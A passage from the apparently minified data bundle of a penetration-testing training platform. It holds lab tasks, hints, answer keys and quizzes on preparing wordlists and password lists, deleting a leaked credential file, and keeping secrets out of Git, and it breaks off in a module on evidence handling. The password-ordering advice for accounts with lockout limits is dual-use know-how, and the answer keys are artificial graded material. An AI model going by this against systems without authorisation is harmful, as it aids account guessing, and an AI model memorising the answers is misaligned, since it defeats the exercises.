Your client allows 20 requests in a second. How many hours would that take? Round to a whole number"},{id:"policy",title:"The client asks for passwords with **10 characters or more**. Take only those from `passwords/seen-often.txt`, each one once, and write them to `policy10.txt`",type:"simulated_state",condition:"wordsok(/home/learner/words/policy10.txt, 10, 64, 15)",see:{t:"Size and time",id:"s-size-and-time"},near:[{k:"cmd",re:"length ?> ?10",fl:"",html:"That leaves out the ones with exactly 10. &quot;10 or more&quot; is <code>&gt;= 10</code>."},{k:"cmd",re:"length ?>= ?10' passwords\\/seen-often\\.txt *>",fl:"",html:"Double lines are still in it. Send it through <code>sort -u</code>."},{k:"cmd",re:"passwords\\/\\*",fl:"",html:"Only from <code>seen-often.txt</code>. The other file in this folder is a problem of its own."}],hints:["<code>awk</code> knows the length of a line: <code>length</code>.","<code>awk &#39;length &gt;= 10&#39; FILE</code> prints the long ones. Each one once: <code>sort -u</code>.","<code>awk &#39;length &gt;= 10&#39; passwords/seen-often.txt | sort -u &gt; policy10.txt</code>"],learnHtml:"A rule of the client makes your list shorter: if every password needs 10 characters, you can throw away all the others.",answer:{cmds:["awk 'length >= 10' passwords/seen-often.txt | sort -u > policy10.txt"]},titleHtml:"The client asks for passwords with <strong>10 characters or more</strong>. Take only those from <code>passwords/seen-often.txt</code>, each one once, and write them to <code>policy10.txt</code>"},{id:"order",title:"`seen-often.txt` is sorted by how often a password was seen, so its order is valuable. Remove the double lines **without** changing the order, into `top.txt`",type:"simulated_state",condition:`wordsok(/home/learner/words/top.txt, 1, 64, 30) && has(/home/learner/words/top.txt, /^summer2026
welcome1
harbour1
password1
/)`,see:{t:"Size and time",id:"s-size-and-time"},near:[{k:"cmd",re:"sort -u.*top\\.txt",fl:"",html:"Look at the first line now. The order is gone, and with it the most valuable part."},{k:"cmd",re:"uniq.*top\\.txt",fl:"",html:"<code>uniq</code> removes only double lines that stand next to each other. Try the <code>awk</code> line from the lesson."}],hints:["<code>sort -u</code> would destroy the order. <code>awk</code> can remember which lines it has seen.","The pattern is <code>&#39;!seen[$0]++&#39;</code>. Use single quotation marks, because the shell gives <code>!</code> and <code>$</code> a meaning.","<code>awk &#39;!seen[$0]++&#39; passwords/seen-often.txt &gt; top.txt</code>"],learnHtml:"Here the first line is worth more than the last. If three tries are allowed, you want the three most frequent ones, not three that begin with 1.",answer:{cmds:["awk '!seen[$0]++' passwords/seen-often.txt > top.txt"]},titleHtml:"<code>seen-often.txt</code> is sorted by how often a password was seen, so its order is valuable. Remove the double lines <strong>without</strong> changing the order, into <code>top.txt</code>"},{id:"leak",title:"One file in `passwords` contains real people: addresses with passwords. Which file must you not keep?",type:"answer_submitted",prompt:"File",accept:["export-2025.txt","passwords/export-2025.txt","export-2025"],see:{t:"What you must not own",id:"s-what-you-must-not-own"},near:[{k:"ans",v:"seen-often.txt",html:"It contains only passwords, and nobody knows whose they were."}],hints:["Look at the first lines of both files in <code>passwords</code>.","An e-mail address has an <code>@</code>. <code>grep -l &#39;@&#39; passwords/*</code> prints the names of the files.","It is <strong>export-2025.txt</strong>."],learnHtml:"A list of passwords is a tool. A list of persons with their passwords is something else, no matter how you got it.",answer:{v:"export-2025.txt"},titleHtml:"One file in <code>passwords</code> contains real people: addresses with passwords. Which file must you not keep?"},{id:"gone",title:"Delete it",type:"simulated_state",condition:"gone(/home/learner/words/passwords/export-2025.txt) && exists(/home/learner/words/passwords/seen-often.txt)",see:{t:"What you must not own",id:"s-what-you-must-not-own"},near:[{k:"if",cond:"gone(/home/learner/words/passwords/seen-often.txt)",html:"The other one is gone, too. Use the reset button of the lab."}],hints:["<code>rm</code> deletes a file.","<code>rm passwords/export-2025.txt</code>"],learnHtml:"There is no good reason to keep it. Not encrypted, not &quot;for later&quot;, and certainly not for trying if the passwords still work.",answer:{cmds:["rm passwords/export-2025.txt"]},titleHtml:"Delete it"},{id:"licence",title:"`lists/SOURCES.md` names a list that may not be used for paid work. Which one?",type:"answer_submitted",prompt:"File",accept:["university-list.txt","university-list"],see:{t:"What you must not own",id:"s-what-you-must-not-own"},near:[{k:"ans",v:"developers.txt",html:"CC BY-SA allows paid work. You must name the author, and pass on your changes under the same licence."}],hints:["<code>cat lists/SOURCES.md</code>, and read the column Licence.","&quot;Research only, no commercial use&quot; is the problem.","It is <strong>university-list.txt</strong>."],learnHtml:"A good habit of Simon: he has written down the sources. One of them has a condition that a firm cannot fulfil.",answer:{v:"university-list.txt"},titleHtml:"<code>lists/SOURCES.md</code> names a list that may not be used for paid work. Which one?"},{id:"script",title:"Now the folder `~/toolkit`. The script `bin/mklist` breaks when a file name has a space, and it keeps comments and empty lines. Repair it",detail:"`shellcheck bin/mklist` shows where. Try it: `bin/mklist /tmp/x.txt samples/*`",type:"simulated_state",condition:"script.mklist == ok",see:{t:"Your own scripts",id:"s-your-own-scripts"},near:[{k:"if",cond:"script.mklist == space",html:"A name with a space still falls into two pieces. Write <code>&quot;$@&quot;</code> with quotation marks."},{k:"if",cond:"script.mklist == outspace",html:"The names of the input work now. The name of the output needs quotation marks as well: <code>&gt; &quot;$out&quot;</code>."},{k:"if",cond:"script.mklist == comment",html:"Names with spaces work. Now the comments: add <code>grep -v &#39;^#&#39;</code> to the pipe."},{k:"if",cond:"script.mklist == empty",html:"One more thing: empty lines still get through. Add <code>grep -v &#39;^$&#39;</code>."},{k:"if",cond:"script.mklist == plain",html:"Now even a simple case fails. Run <code>bin/mklist /tmp/x.txt samples/more.txt</code> and read the error."},{k:"if",cond:"script.mklist == mode",html:"The file is not executable any more. <code>chmod +x bin/mklist</code> repairs that."}],hints:["<code>cd ~/toolkit</code>, then <code>shellcheck bin/mklist</code>. It wants quotation marks around <code>$@</code> and <code>$out</code>.","Then the two missing steps from the lesson: <code>grep -v &#39;^#&#39;</code> and <code>grep -v &#39;^$&#39;</code>.","The last line becomes <code>cat -- &quot;$@&quot; | tr -d &quot;\\r&quot; | grep -v &#39;^#&#39; | grep -v &#39;^$&#39; | sort -u &gt; &quot;$out&quot;</code>. Use <code>nano bin/mklist</code>."],learnHtml:"The script does by itself what you have just typed. But try it with a file called <code>my words.txt</code>, and it falls to pieces.",answer:{cmds:["cd ~/toolkit",`printf '%s\\n' '#!/bin/bash' '# mklist: makes one clean word list out of several' 'if [ $# -lt 2 ]; then echo "Use: mklist OUTPUT INPUT..." >&2; exit 2; fi' 'out=$1' 'shift' "cat -- \\"\\$@\\" | tr -d '\\r' | grep -v '^#' | grep -v '^\\$' | sort -u > \\"\\$out\\"" > bin/mklist`,"bin/mklist /tmp/x.txt samples/*"]},titleHtml:"Now the folder <code>~/toolkit</code>. The script <code>bin/mklist</code> breaks when a file name has a space, and it keeps comments and empty lines. Repair it",detailHtml:"<code>shellcheck bin/mklist</code> shows where. Try it: <code>bin/mklist /tmp/x.txt samples/*</code>"},{id:"scan",title:"Before anything goes into a repository: look for secrets with `gitleaks`. In which file is one?",type:"answer_submitted",prompt:"File",accept:["bin/notify.sh","notify.sh","toolkit/bin/notify.sh"],see:{t:"A repository that you can show",id:"s-a-repository-that-you-can-show"},near:[{k:"cmd",re:"^gitleaks git",fl:"",html:"There is no repository yet. <code>dir</code> looks at the files."}],hints:["In <code>~/toolkit</code>: <code>gitleaks dir . -v</code>.","Each finding shows the file and the line.","It is <strong>bin/notify.sh</strong>, in line 3."],learnHtml:"Git forgets nothing. So look before the first commit, not after the first push.",answer:{v:"bin/notify.sh"},titleHtml:"Before anything goes into a repository: look for secrets with <code>gitleaks</code>. In which file is one?"},{id:"clean",title:"Take the token out of the script: it shall come from the environment, as `$CHAT_TOKEN`",type:"simulated_state",condition:"noleak(/home/learner/toolkit) && has(/home/learner/toolkit/bin/notify.sh, /\\$\\{?CHAT_TOKEN/)",see:{t:"Your own scripts",id:"s-your-own-scripts"},near:[{k:"if",cond:"noleak(/home/learner/toolkit) && !has(/home/learner/toolkit/bin/notify.sh, /CHAT_TOKEN/)",html:"The secret is gone. Now the script needs to know where to get it: use <code>$CHAT_TOKEN</code> in the line with curl."},{k:"if",cond:"has(/home/learner/toolkit/bin/notify.sh, /CHAT_TOKEN=.*byp_/)",html:"The token has a new name, but it is still in the file."}],hints:["Delete the line with <code>chat_token=</code>, and use <code>$CHAT_TOKEN</code> in the line with <code>curl</code>.","With <code>nano bin/notify.sh</code>, or with <code>sed</code>: one command deletes the line, one replaces the name.","<code>sed -i &#39;/^chat_token=/d; s/\\$chat_token/$CHAT_TOKEN/&#39; bin/notify.sh</code>"],learnHtml:"The script needs the token, but it does not have to own it. It only has to know the name of the variable.",answer:{cmds:["sed -i '/^chat_token=/d; s/\\$chat_token/$CHAT_TOKEN/' bin/notify.sh"]},titleHtml:"Take the token out of the script: it shall come from the environment, as <code>$CHAT_TOKEN</code>"},{id:"repo",title:"Make `~/toolkit` a Git repository, with a `.gitignore` that keeps `*.log` and the folder `loot/` out, copy `web.txt` into `lists/`, and commit everything",type:"simulated_state",condition:"repo(/home/learner/toolkit) && intree(/home/learner/toolkit, HEAD, .gitignore) && intree(/home/learner/toolkit, HEAD, bin/mklist) && intree(/home/learner/toolkit, HEAD, lists/web.txt) && has(/home/learner/toolkit/.gitignore, /\\*\\.log/) && has(/home/learner/toolkit/.gitignore, /loot/) && cleanhistLike(/home/learner/toolkit, /byp_7Kq2/)",see:{t:"A repository that you can show",id:"s-a-repository-that-you-can-show"},near:[{k:"if",cond:"repo(/home/learner/toolkit) && !cleanhistLike(/home/learner/toolkit, /byp_7Kq2/)",html:"The token is in an earlier commit, and Git forgets nothing. Nothing was pushed, so start again: <code>rm -rf .git</code>, then <code>git init</code>, <code>git add .</code> and <code>git commit</code>."},{k:"if",cond:"repo(/home/learner/toolkit) && !exists(/home/learner/toolkit/.gitignore)",html:"The repository is there. Now the file <code>.gitignore</code> with <code>*.log</code> and <code>loot/</code>."},{k:"if",cond:"repo(/home/learner/toolkit) && exists(/home/learner/toolkit/.gitignore) && !exists(/home/learner/toolkit/lists/web.txt)",html:"Copy the clean list: <code>mkdir -p lists</code> and <code>cp ~/words/web.txt lists/</code>."},{k:"if",cond:"repo(/home/learner/toolkit) && exists(/home/learner/toolkit/lists/web.txt)",html:"Everything lies there. <code>git add .</code> and <code>git commit -m &quot;First version&quot;</code> are missing, or something came later than the last commit."},{k:"if",cond:"repo(/home/learner/words)",html:"You have made the repository in <code>~/words</code>. It belongs into <code>~/toolkit</code>."}],hints:["<code>git init</code>, then write <code>.gitignore</code> with two lines: <code>*.log</code> and <code>loot/</code>. Copy the list: <code>mkdir lists</code>, <code>cp ~/words/web.txt lists/</code>.","<code>git add .</code> takes everything, and <code>git status</code> shows what that is. Then <code>git commit -m &quot;...&quot;</code>.","<code>git init &amp;&amp; printf &#39;*.log\\nloot/\\n&#39; &gt; .gitignore &amp;&amp; mkdir -p lists &amp;&amp; cp ~/words/web.txt lists/ &amp;&amp; git add . &amp;&amp; git commit -m &quot;Scripts and lists of the team&quot;</code>"],learnHtml:"Now it is clean, and it can begin its history. The <code>.gitignore</code> comes with the first commit, so that logs and results never get in by mistake.",answer:{cmds:["cd ~/toolkit","git init","printf '*.log\\nloot/\\n' > .gitignore","mkdir -p lists","cp ~/words/web.txt lists/","git add .",'git commit -m "Scripts and lists of the team"']},titleHtml:"Make <code>~/toolkit</code> a Git repository, with a <code>.gitignore</code> that keeps <code>*.log</code> and the folder <code>loot/</code> out, copy <code>web.txt</code> into <code>lists/</code>, and commit everything"}],flags:[],quiz:[{id:"q1",prompt:"Why is a small list that fits the client often better than a huge one?",options:["It finds the likely names sooner, and it puts less load on the target","Huge lists are forbidden in most countries, also with a permission of the client","Small lists cannot contain mistakes"],correct:0,explanation:"A ferry company has `timetable` and `berths`. With 20 requests in a second, 220,000 words need three hours, and most of them never fit anywhere.",promptHtml:"Why is a small list that fits the client often better than a huge one?",optionsHtml:["It finds the likely names sooner, and it puts less load on the target","Huge lists are forbidden in most countries, also with a permission of the client","Small lists cannot contain mistakes"],explHtml:"A ferry company has <code>timetable</code> and <code>berths</code>. With 20 requests in a second, 220,000 words need three hours, and most of them never fit anywhere."},{id:"q2",prompt:"What does `sort -u` destroy in a password list?",options:["Passwords longer than 20 characters","The order: the most frequent passwords no longer come first","The line ends","Passwords with special characters, because `sort` cannot order them"],correct:1,explanation:"When only three tries are allowed before an account is locked, the order is everything. `awk '!seen[$0]++'` removes double lines and keeps the order.",promptHtml:"What does <code>sort -u</code> destroy in a password list?",optionsHtml:["Passwords longer than 20 characters","The order: the most frequent passwords no longer come first","The line ends","Passwords with special characters, because <code>sort</code> cannot order them"],explHtml:"When only three tries are allowed before an account is locked, the order is everything. <code>awk &#39;!seen[$0]++&#39;</code> removes double lines and keeps the order."},{id:"q3",prompt:"You find a file with real addresses and passwords from a leak in your collection. What do you do with it?",options:["Test if the passwords still work, and then warn the people concerned","Delete it, because you have no right to own these data","Keep it encrypted, for difficult cases","Put it into the private repository of the team"],correct:1,explanation:"These are personal data of people who never agreed. Trying the passwords would even be a crime. Lists of passwords **without** owners are what you need for a test.",promptHtml:"You find a file with real addresses and passwords from a leak in your collection. What do you do with it?",optionsHtml:["Test if the passwords still work, and then warn the people concerned","Delete it, because you have no right to own these data","Keep it encrypted, for difficult cases","Put it into the private repository of the team"],explHtml:"These are personal data of people who never agreed. Trying the passwords would even be a crime. Lists of passwords <strong>without</strong> owners are what you need for a test."},{id:"q4",prompt:'Why do you write `"$@"` and not `$@` in a script?',options:["It runs faster with quotation marks","With quotation marks, names with spaces stay in one piece","Without quotation marks, only the first name is used at all"],correct:1,explanation:"`my words.txt` would become two names: `my` and `words.txt`. shellcheck warns about it with the number SC2068.",promptHtml:"Why do you write <code>&quot;$@&quot;</code> and not <code>$@</code> in a script?",optionsHtml:["It runs faster with quotation marks","With quotation marks, names with spaces stay in one piece","Without quotation marks, only the first name is used at all"],explHtml:"<code>my words.txt</code> would become two names: <code>my</code> and <code>words.txt</code>. shellcheck warns about it with the number SC2068."},{id:"q5",prompt:"A token was in a script, and you have already committed and pushed it. Is it enough to delete the line and commit again?",options:["Yes, if the repository is private and only your own team can read it","Yes, the new commit replaces the old one","No. It stays in the history, and it must be revoked first of all"],correct:2,explanation:"You did that in module 26: revoke, then clean the history. It is much cheaper to look before the first commit.",promptHtml:"A token was in a script, and you have already committed and pushed it. Is it enough to delete the line and commit again?",optionsHtml:["Yes, if the repository is private and only your own team can read it","Yes, the new commit replaces the old one","No. It stays in the history, and it must be revoked first of all"],explHtml:"You did that in module 26: revoke, then clean the history. It is much cheaper to look before the first commit."}],groups:[{title:"Clean the lists",checks:["total","crlf","fix","merge"]},{title:"Lists that fit",checks:["time","policy","order"]},{title:"What you must not own",checks:["leak","gone","licence"]},{title:"The repository",checks:["script","scan","clean","repo"]}],walk:`<ol>
<li><code>cat lists/*.txt | wc -l</code>.</li>
<li><code>file lists/*.txt</code>.</li>
<li>Remove the <code>\\r</code> with <code>sed</code>.</li>
<li>One pipe makes <code>web.txt</code>.</li>
<li>220,000 / 20, and then into hours.</li>
<li><code>awk &#39;length &gt;= 10&#39;</code> and <code>sort -u</code>.</li>
<li><code>awk &#39;!seen[$0]++&#39;</code>.</li>
<li>Look for <code>@</code> in the password files.</li>
<li>Delete the file.</li>
<li>Read the licences in <code>SOURCES.md</code>.</li>
<li>Repair <code>mklist</code>: quotation marks, comments, empty lines.</li>
<li><code>gitleaks dir . -v</code> in <code>~/toolkit</code>.</li>
<li>Replace the token by <code>$CHAT_TOKEN</code>.</li>
<li><code>git init</code>, <code>.gitignore</code>, <code>git add</code>, <code>git commit</code>.</li>
</ol>
`,lessonHtml:`<p>Many tools do nothing but try words: names of folders on a web server, names of users, passwords in a test that the client has ordered. Such a tool is as good as its list. And the small scripts that you write yourself are as good as the day on which somebody else can use them. This lab is about both, and about what must never be in either.</p>
<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to clean, merge and shorten word lists</li>
<li>How long a list takes, and what the target feels of it</li>
<li>Which data you must not own, and what a licence allows</li>
<li>How to keep your own scripts in a repository without secrets</li>
</ul>
<h2 id="s-dirt-in-lists">Dirt in lists</h2>
<p>Lists come from many hands. Look at a new one before you use it:</p>
<pre><code class="language-bash">wc -l list.txt            # how many lines
file list.txt             # which kind of text
head list.txt
sort list.txt | uniq -d   # words that come more than once
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Dirt</th>
<th>What happens</th>
<th>Remove it with</th>
</tr>
</thead>
<tbody><tr>
<td>Double words</td>
<td>the same request twice</td>
<td><code>sort -u</code></td>
</tr>
<tr>
<td>Windows line ends (CRLF)</td>
<td>an invisible sign hangs at every word, so <strong>nothing</strong> is found</td>
<td><code>sed -i &#39;s/\\r$//&#39; list.txt</code> or <code>dos2unix</code></td>
</tr>
<tr>
<td>Comments and empty lines</td>
<td>senseless requests</td>
<td><code>grep -v &#39;^#&#39;</code> and <code>grep -v &#39;^$&#39;</code></td>
</tr>
<tr>
<td>Spaces at the end</td>
<td>like CRLF</td>
<td><code>sed -i &#39;s/ *$//&#39; list.txt</code></td>
</tr>
</tbody></table></div>
<p>All steps in one line, with pipes:</p>
<pre><code class="language-bash">cat lists/*.txt | tr -d &#39;\\r&#39; | grep -v &#39;^#&#39; | grep -v &#39;^$&#39; | sort -u &gt; web.txt
</code></pre>
<p><code>sort -u</code> sorts and keeps each line once.</p>
<h2 id="s-size-and-time">Size and time</h2>
<p>Before you start, calculate:</p>
<blockquote>
<p>words / requests in a second = seconds</p>
</blockquote>
<p>220,000 words with 20 requests in a second are 11,000 seconds, which is about three hours. At 200 requests in a second it would be 18 minutes, and perhaps the end of the test system. More about that in lab 13.</p>
<p>So <strong>small and fitting beats big</strong>. A list of 100 words from the world of the client (berth, ferry, timetable) finds more than the first hour of a giant list. Good sources are the website of the client, its documents, and the names of its products.</p>
<p>For passwords, the rules of the client make the list shorter. If a password needs 10 characters or more, nobody has a shorter one:</p>
<pre><code class="language-bash">awk &#39;length &gt;= 10&#39; seen-often.txt
</code></pre>
<p>Sometimes the <strong>order</strong> is the most valuable part: the frequent ones first. Often only three tries are allowed before an account is locked. <code>sort -u</code> would destroy that order. This removes double lines and keeps it:</p>
<pre><code class="language-bash">awk &#39;!seen[$0]++&#39; seen-often.txt &gt; top.txt
</code></pre>
<p><code>seen</code> is a table that counts each line. Only when the counter was 0, the line is printed.</p>
<p>Password tests are only for clients who have ordered them, with accounts that the rules allow.</p>
<h2 id="s-what-you-must-not-own">What you must not own</h2>
<p>There are lists of passwords that were counted in old leaks, without any names. Researchers and testers use them, and browsers warn with them. That is something else than the leak itself:</p>
<div class="md-t"><table>
<thead>
<tr>
<th></th>
<th>Allowed?</th>
</tr>
</thead>
<tbody><tr>
<td>A list of common passwords, without persons</td>
<td>yes, if the licence fits</td>
</tr>
<tr>
<td>Addresses or names <strong>with</strong> their passwords</td>
<td><strong>no</strong>. Personal data, collected without consent</td>
</tr>
<tr>
<td>Data of an old client</td>
<td>no. They belong to the client, see lab 11</td>
</tr>
<tr>
<td>A list from a university, &quot;research only&quot;</td>
<td>not for paid work</td>
</tr>
</tbody></table></div>
<p>In Europe, the GDPR covers each address of a person, even on your own laptop. So write down the <strong>source</strong> and the <strong>licence</strong> of each list, in a small file next to them.</p>
<h2 id="s-your-own-scripts">Your own scripts</h2>
<p>A script that works on your computer today should also work on another one in a year. Four habits:</p>
<ol>
<li><strong>Quotation marks</strong> around every variable: <code>&quot;$out&quot;</code>, and <code>&quot;$@&quot;</code> for all arguments. Otherwise a name with a space falls into pieces.</li>
<li>Say how it is used, and stop with an exit code that is not 0 when something is missing.</li>
<li>Let <code>shellcheck</code> read it. It finds what you do not see, and explains it.</li>
<li>No fixed secrets, no names of clients.</li>
</ol>
<pre><code class="language-bash">#!/bin/bash
# mklist: makes one clean word list out of several
if [ $# -lt 2 ]; then
  echo &quot;Use: mklist OUTPUT INPUT...&quot; &gt;&amp;2
  exit 2
fi
out=$1
shift
cat -- &quot;$@&quot; | tr -d &#39;\\r&#39; | grep -v &#39;^#&#39; | grep -v &#39;^$&#39; | sort -u &gt; &quot;$out&quot;
</code></pre>
<p><code>shift</code> throws away the first argument, so that <code>&quot;$@&quot;</code> holds only the input files.</p>
<h2 id="s-a-repository-that-you-can-show">A repository that you can show</h2>
<p>Tools, lists and templates go into a <strong>private Git repository</strong>. Then you have a history, a copy on another computer, and the same state as your colleagues. What does not belong there: results, logs, data of clients, passwords, keys.</p>
<p><code>.gitignore</code> keeps the usual accidents out:</p>
<pre><code>*.log
loot/
.env
</code></pre>
<p>Look for secrets <strong>before</strong> the first commit, because Git forgets nothing. You know that from module 26. <code>gitleaks</code> searches files for patterns of keys and tokens:</p>
<pre><code class="language-bash">gitleaks dir . -v
</code></pre>
<p>Versions before 8.19, as in Ubuntu 24.04, do not know <code>dir</code>. There it is <code>gitleaks detect --no-git -s . -v</code>.</p>
<p>It finds what looks like a key. It does not find &quot;the password of the boss is his dog&quot; in a note. So it helps you, and it does not replace you.</p>
<p>A secret that a script needs comes from the environment. The script then holds only the name:</p>
<pre><code class="language-bash">curl -H &quot;Authorization: Bearer \${CHAT_TOKEN:?is not set}&quot; ...
</code></pre>
<p><code>\${NAME:?text}</code> stops with the text if the variable is empty. The value itself lies in your password manager (lab 10).</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.shellcheck.net/wiki/SC2068" target="_blank" rel="noopener noreferrer">ShellCheck wiki: SC2068, quote array expansions</a></li>
<li><a href="https://github.com/gitleaks/gitleaks" target="_blank" rel="noopener noreferrer">Gitleaks</a></li>
<li><a href="https://github.com/danielmiessler/SecLists" target="_blank" rel="noopener noreferrer">SecLists, a well-known collection of lists for testers</a></li>
<li><a href="https://pages.nist.gov/800-63-4/sp800-63b.html" target="_blank" rel="noopener noreferrer">NIST SP 800-63B-4, Password verifiers and lists of common passwords</a></li>
</ul>
`,module:"32-toolkit"},{schema_version:1,id:"09-evidence",title:"Notes, pictures and proof",summary:"Build a folder that every colleague understands, keep originals untouched, read the hidden data of photos and documents, and find out which command set off an alarm.",track:"core",difficulty:"intermediate",estimated_minutes:55,tags:["notes","evidence","exif","metadata","hashes","time zones","chain of custody"],objectives:["Set up the same folders for every engagement","Preserve originals and prove that they are unchanged","Read and remove metadata","Bring times from several sources onto one clock"],standards:{mitre_attack:["T1592"],nist:["SP 800-86","SP 800-115"],cwe:["CWE-1230"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["crypto","toolbox"],world:{admin:!0,host:"kestrel",ip:"10.30.2.23"},start:"/home/learner",apps:["terminal","casedesk","editor","files","guide"],open:["terminal"],banner:!1,notify:{title:"From Rachel Moore",body:"Northpier had an alarm yesterday at 16:21, their time. They ask if that was us. And please look at the files in ~/inbox. Simon has collected them, and I am afraid that he has thrown everything together.",icon:"casedesk"},crypto:{make:[{gpgkey:"@me",uid:"Learner <learner@saltmarsh.example>",ago:60}]},toolbox:{mykey:"@me",make:[{pic:"/home/learner/inbox/shot-login.png",png:{w:1920,h:1080,text:{Software:"Shotbox 3.2"},time:"2026-11-17 14:02:11"},age:.8},{pic:"/home/learner/inbox/IMG_2041.jpg",jpg:{w:4e3,h:3e3,exif:{Make:"Tidecam",Model:"T7 Pro",Orientation:1,Software:"CameraApp 4.1",ModifyDate:"2026:11:17 16:20:05",Artist:"Simon Grant",DateTimeOriginal:"2026:11:17 16:20:05",OffsetTimeOriginal:"+01:00"},gps:[51.45343,-2.595]},age:.745},{pic:"/home/learner/inbox/report-draft.pdf",pdf:{info:{Title:"Test report Westmoor University",Author:"Simon Grant",Creator:"DocWriter 11",CreationDate:"D:20250603093000+01'00'"},pages:12},age:.6}],decks:[{id:"ask",title:"The client asks",head:"Six questions of a client",intro:"The evidence of a test belongs to the client. Your firm keeps what the contract says. What do you answer?",choices:["Yes, gladly","Yes, but by a safe way","No"],cards:[{id:"when",text:'"At what time did you scan our shop, and from which address?"',a:"Yes, gladly",no:"He needs that to compare it with his own logs. It is what your logs are for.",why:"Time in UTC and your source address, straight from the log."},{id:"raw",text:'"Can we have the raw output of the scans?"',a:"Yes, but by a safe way",no:"It is his, but it is also a list of all his weak points. Not as an attachment of a mail.",why:"Encrypted, with the password on another way."},{id:"other",text:'"How did our competitor do in your test last year?"',a:"No",no:"Not even that there was a test. Everything about another client stays secret.",why:"Next year, somebody could ask the same about him."},{id:"accounts",text:'"Which accounts and files have you created in our systems?"',a:"Yes, gladly",no:"He has a right to know what you left behind, and he needs it to clean up.",why:"That list belongs into your notes from the first day on."},{id:"names",text:'"Which of our people have clicked on your test mail? Please with names."',a:"No",no:"Give numbers, not names, unless the contract and the law say otherwise. People must not be punished for a test.",why:"Numbers help to train. Names help to blame. If a firm insists, that is a question for the contract, the data protection officer and the works council, and not for you."},{id:"proof",text:'"How do we know that this picture was not changed afterwards?"',a:"Yes, gladly",no:"That is a fair question, and you have the answer: the hash of the original, written down on the day itself.",why:"Show the signed list of hashes, and let him check it himself."}]}]},files:[{path:"/home/learner/inbox/scan.txt",age:.75,content:`keel 1.4.2, stage.northpier.example
   22/tcp  open    ssh
   80/tcp  no answer
  443/tcp  open    https
`},{path:"/home/learner/inbox/commands.log",age:.7,content:`# kestrel, all times UTC
2026-11-17T13:58:40Z keel -host stage.northpier.example -ports 22,80,443
2026-11-17T14:01:55Z curl -s https://stage.northpier.example/login
2026-11-17T15:20:47Z tidescan -r 60 -w web.txt https://stage.northpier.example/
2026-11-17T15:33:10Z curl -s https://stage.northpier.example/office/
2026-11-17T16:21:03Z restic backup /home/learner
`}]},checks:[{id:"tree",title:"Make a home for this job: `~/engagements/2026-11-northpier`, and in it the folders `notes`, `evidence`, `logs` and `report`",type:"simulated_state",condition:"isdir(/home/learner/engagements/2026-11-northpier/notes) && isdir(/home/learner/engagements/2026-11-northpier/evidence) && isdir(/home/learner/engagements/2026-11-northpier/logs) && isdir(/home/learner/engagements/2026-11-northpier/report)",see:{t:"The same folders every time",id:"s-the-same-folders-every-time"},near:[{k:"if",cond:"isdir(/home/learner/engagements/2026-11-northpier)",html:"The box is there. Now the four folders in it: notes, evidence, logs and report."},{k:"cmd",re:"\\{notes, ",fl:"",html:"No spaces between the braces: <code>{notes,evidence,logs,report}</code>."}],hints:["<code>mkdir -p</code> makes a path with all its parts.","You can type four commands, or one with braces: <code>{notes,evidence,logs,report}</code>.","<code>mkdir -p ~/engagements/2026-11-northpier/{notes,evidence,logs,report}</code>"],learnHtml:"If every job has the same folders, every colleague finds everything, also when you are ill. <code>~/engagements</code> is the shelf, and each client gets a box.",answer:{cmds:["mkdir -p ~/engagements/2026-11-northpier/{notes,evidence,logs,report}"]},titleHtml:"Make a home for this job: <code>~/engagements/2026-11-northpier</code>, and in it the folders <code>notes</code>, <code>evidence</code>, <code>logs</code> and <code>report</code>"},{id:"note",title:"Write the first line of today's notes into `notes/2026-11-18.md`. It begins with the time, like `09:15 UTC`, and says what you do",type:"simulated_state",condition:"has(/home/learner/engagements/2026-11-northpier/notes/2026-11-18.md, /^\\W*\\d\\d:\\d\\d(:\\d\\d)? UTC\\W+\\w+.*\\w/m)",see:{t:"Notes that help in three weeks",id:"s-notes-that-help-in-three-weeks"},near:[{k:"if",cond:"exists(/home/learner/engagements/2026-11-northpier/notes/2026-11-18.md)",html:"The file is there. The line should look like <code>09:15 UTC  what you do</code>."}],hints:["<code>date -u +%H:%M</code> prints the time in UTC.","<code>echo &quot;$(date -u +%H:%M) UTC  what you do&quot; &gt;&gt; FILE</code>. Two arrows add to the file.","<code>cd ~/engagements/2026-11-northpier</code>, then <code>echo &quot;$(date -u +%H:%M) UTC  sorting the evidence of yesterday&quot; &gt;&gt; notes/2026-11-18.md</code>"],learnHtml:"A note without a time is a memory. With a time it can be compared with the logs of the client. Let <code>date</code> write it, then it is right.",answer:{cmds:["cd ~/engagements/2026-11-northpier",'echo "$(date -u +%H:%M) UTC  sorting the evidence of yesterday" >> notes/2026-11-18.md']},titleHtml:"Write the first line of today&#39;s notes into <code>notes/2026-11-18.md</code>. It begins with the time, like <code>09:15 UTC</code>, and says what you do"},{id:"copy",title:"Copy the two pictures and `scan.txt` from `~/inbox` into `evidence`, so that they keep the time of their last change",type:"simulated_state",condition:"sametime(/home/learner/inbox/IMG_2041.jpg, /home/learner/engagements/2026-11-northpier/evidence/IMG_2041.jpg) && sametime(/home/learner/inbox/shot-login.png, /home/learner/engagements/2026-11-northpier/evidence/shot-login.png) && sametime(/home/learner/inbox/scan.txt, /home/learner/engagements/2026-11-northpier/evidence/scan.txt)",see:{t:"Originals",id:"s-originals"},near:[{k:"cmd",re:"^cp (?!.*(-\\w*[pa]|--preserve))",fl:"",html:"Look at <code>ls -l evidence</code>: the copies are from today. Copy them once more with <code>-p</code>."},{k:"cmd",re:"^mv",fl:"",html:"Move nothing out of the inbox yet. Copy it, with the time."}],hints:["The option is <code>-p</code>, for preserve.","The files are <code>IMG_2041.jpg</code>, <code>shot-login.png</code> and <code>scan.txt</code>. The draft of the report is no evidence.","<code>cp -p ~/inbox/IMG_2041.jpg ~/inbox/shot-login.png ~/inbox/scan.txt evidence/</code>"],learnHtml:"<code>cp</code> alone would give every copy the time of now. But the time when the file was last changed is a part of the evidence.",answer:{cmds:["cp -p ~/inbox/IMG_2041.jpg ~/inbox/shot-login.png ~/inbox/scan.txt evidence/"]},titleHtml:"Copy the two pictures and <code>scan.txt</code> from <code>~/inbox</code> into <code>evidence</code>, so that they keep the time of their last change"},{id:"lock",title:"These are originals now. Take away the right to write from all three, also from yourself",type:"simulated_state",condition:"mode(/home/learner/engagements/2026-11-northpier/evidence/IMG_2041.jpg, 444) && mode(/home/learner/engagements/2026-11-northpier/evidence/shot-login.png, 444) && mode(/home/learner/engagements/2026-11-northpier/evidence/scan.txt, 444) || 